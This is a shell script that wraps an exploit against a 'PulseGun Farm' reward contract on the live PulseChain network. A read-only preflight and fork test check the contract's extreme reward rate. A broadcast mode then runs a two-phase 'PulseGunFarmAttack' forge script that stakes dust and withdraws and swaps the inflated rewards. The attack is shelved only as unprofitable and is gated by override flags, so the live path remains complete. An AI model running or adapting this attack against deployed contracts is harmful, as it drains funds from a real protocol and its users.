#!/usr/bin/env bash
# EX-152 PulseGun Farm dust-emission capture — guarded wrapper (PulseChain, chain id 369).
# VERDICT: NO-GO (no_go): local max net ~$0.0077 after gas; official pair TVL 3,277 WPLS (~$0.017);
# cross-chain bridge minimum + 0.3% repatriation fee far exceed gross profit.
# Default mode is read-only preflight + fork verification. Never put keys in files or commands.
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL_EFF="${RPC_URL:-${PULSECHAIN_RPC_URL:-https://rpc.pulsechain.com}}"
MC=0x1b9DD75c79Ef7308bC9aD449A9171fC5406403D8
GUN=0xa39e7837B0c283e7ce07cfA7ca3DeEe58fbcbCd8
PEPE_PAIR=0x36Aa4EDFde9B604c50dc138657646AEd8e0628Bc
OFFICIAL_PAIR=0x9f498D94947ff4cF93F01c7f86C2f35f04683E6F
WPLSDAI=0xE56043671df55dE5CDf8459710433C10324DE0aE
WPLS=0xA1077a294dDE1B09bB078844df40758a5D0f9a27
AUTH=0xa79803f3168d0e34284bC127152F0e28d48270F2
MC_HASH=0x420c5249c18b3c8ecb6a20fc2fdcbbb3686a43f2ef952e79cdf0ac2c3ea32d45
GUN_HASH=0x0128dba70ff7bbd742967875e70821974f3e7c33d771b352df67aac1285cec3f
PIN_BLOCK="${PIN_BLOCK:-28391397}"
MAX_BASE_FEE_WEI="${MAX_BASE_FEE_WEI:-2000000000000000}"
MODE="${1:---dry-run}"

preflight() {
  echo "== EX-152 PulseGun Farm preflight (read-only) =="
  local chain head bhash ts hash
  chain=$(cast chain-id --rpc-url "$RPC_URL_EFF")
  [ "$chain" = "369" ] || { echo "ABORT: chain id $chain != 369 (PulseChain)" >&2; exit 1; }
  head=$(cast block-number --rpc-url "$RPC_URL_EFF")
  ts=$(cast block "$head" --field timestamp --rpc-url "$RPC_URL_EFF")
  bhash=$(cast block "$head" --field hash --rpc-url "$RPC_URL_EFF")
  local basefee
  basefee_hex=$(cast block "$head" --json --rpc-url "$RPC_URL_EFF" | jq -r '.baseFeePerGas // .data.baseFeePerGas')
  [ -n "$basefee_hex" ] && [ "$basefee_hex" != "null" ] || { echo "ABORT: could not read base fee" >&2; exit 1; }
  basefee=$(cast --to-dec "$basefee_hex")
  echo "chain_id=369 head_block=$head head_hash=$bhash head_timestamp=$ts baseFeeWei=$basefee"
  [ "$basefee" -le "$MAX_BASE_FEE_WEI" ] || { echo "ABORT: base fee $basefee exceeds break-even threshold $MAX_BASE_FEE_WEI wei/gas" >&2; exit 1; }

  hash=$(cast keccak "$(cast code $MC --rpc-url "$RPC_URL_EFF")")
  [ "$hash" = "$MC_HASH" ] || { echo "ABORT: MasterChef codehash changed: $hash" >&2; exit 1; }
  hash=$(cast keccak "$(cast code $GUN --rpc-url "$RPC_URL_EFF")")
  [ "$hash" = "$GUN_HASH" ] || { echo "ABORT: GunToken codehash changed: $hash" >&2; exit 1; }
  echo "MasterChef and GunToken codehashes OK"

  local gpb alloc last fee
  gpb=$(cast call $MC "GunPerBlock()(uint256)" --json --rpc-url "$RPC_URL_EFF" | jq -r '.[0] // .')
  local pinfo
  pinfo=$(cast call $MC "poolInfo(uint256)(address,uint256,uint256,uint256,uint16)" 6 --json --rpc-url "$RPC_URL_EFF")
  alloc=$(echo "$pinfo" | jq -r '.[1]')
  last=$(echo "$pinfo" | jq -r '.[2]')
  fee=$(echo "$pinfo" | jq -r '.[4]')
  echo "GunPerBlock=$gpb pool6_alloc=$alloc lastRewardBlock=$last depositFeeBP=$fee"
  [ "$gpb" = "1000000000000000000000000000000000000000000" ] || { echo "ABORT: GunPerBlock changed" >&2; exit 1; }
  [ "$alloc" = "10000" ] || { echo "ABORT: pool6 allocPoint changed" >&2; exit 1; }
  echo "official pair reserves (WPLS,Gun): $(cast call $OFFICIAL_PAIR "getReserves()(uint112,uint112,uint32)" --json --rpc-url "$RPC_URL_EFF" | jq -c .)"
  echo "PEPE/WPLS pair reserves (PEPE,WPLS): $(cast call $PEPE_PAIR "getReserves()(uint112,uint112,uint32)" --json --rpc-url "$RPC_URL_EFF" | jq -c .)"
  echo "WPLS/DAI pair reserves (WPLS,DAI): $(cast call $WPLSDAI "getReserves()(uint112,uint112,uint32)" --json --rpc-url "$RPC_URL_EFF" | jq -c .)"
  echo 'preflight OK; NOTE: on-chain local max ~2078 WPLS gross (~$0.011), official pair cap ~$0.017 (under $5).'
}

case "$MODE" in
  --dry-run)
    preflight
    echo "[dry-run] Running fork verification at block $PIN_BLOCK (no broadcast)"
    forge test --fork-url "$RPC_URL_EFF" --fork-block-number "$PIN_BLOCK" \
      --match-path test/PulseGunForkVerification.t.sol -vv
    echo 'DRY-RUN COMPLETE. EX-152 is NO-GO (no_go): expected realizable profit after treasury routing is <= $0; do not broadcast.'
    ;;
  --broadcast)
    : "${PRIVATE_KEY:?set PRIVATE_KEY in env only (never commit)}"
    [ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES to broadcast" >&2; exit 1; }
    [ "${CONFIRM_NO_GO_OVERRIDE:-NO}" = "YES" ] || { echo "ABORT: EX-152 is NO-GO; set CONFIRM_NO_GO_OVERRIDE=YES only if you accept the loss/tiny-profit risk" >&2; exit 1; }
    preflight
    read -r -p "Type BROADCAST to send phase 1 (dust stake) then phase 2 after 1+ block: " ok
    [ "$ok" = "BROADCAST" ] || { echo "aborted"; exit 1; }
    export WPLS_IN="${WPLS_IN:-2933642}"
    echo "[LIVE] phase 1 deposit (WPLS_IN=$WPLS_IN wei)"
    PHASE=deposit forge script src/PulseGunFarmAttack.s.sol:PulseGunFarmAttack \
      --rpc-url "$RPC_URL_EFF" --broadcast --slow -vvvv
    local_after=$(cast block-number --rpc-url "$RPC_URL_EFF")
    echo "waiting for at least one new block after $local_after..."
    for i in $(seq 1 120); do
      cur=$(cast block-number --rpc-url "$RPC_URL_EFF")
      if [ "$cur" -gt "$local_after" ]; then break; fi
      sleep 2
    done
    cur=$(cast block-number --rpc-url "$RPC_URL_EFF")
    [ "$cur" -gt "$local_after" ] || { echo "ABORT: no new block observed; phase 2 NOT sent" >&2; exit 1; }
    echo "[LIVE] phase 2 withdraw + Gun->WPLS swap at block $cur"
    PHASE=withdraw forge script src/PulseGunFarmAttack.s.sol:PulseGunFarmAttack \
      --rpc-url "$RPC_URL_EFF" --broadcast --slow -vvvv
    ;;
  *)
    echo "usage: $0 [--dry-run|--broadcast] (export RPC_URL; for broadcast also PRIVATE_KEY, CONFIRM_BROADCAST=YES, CONFIRM_NO_GO_OVERRIDE=YES, optional WPLS_IN)" >&2
    exit 2
    ;;
esac
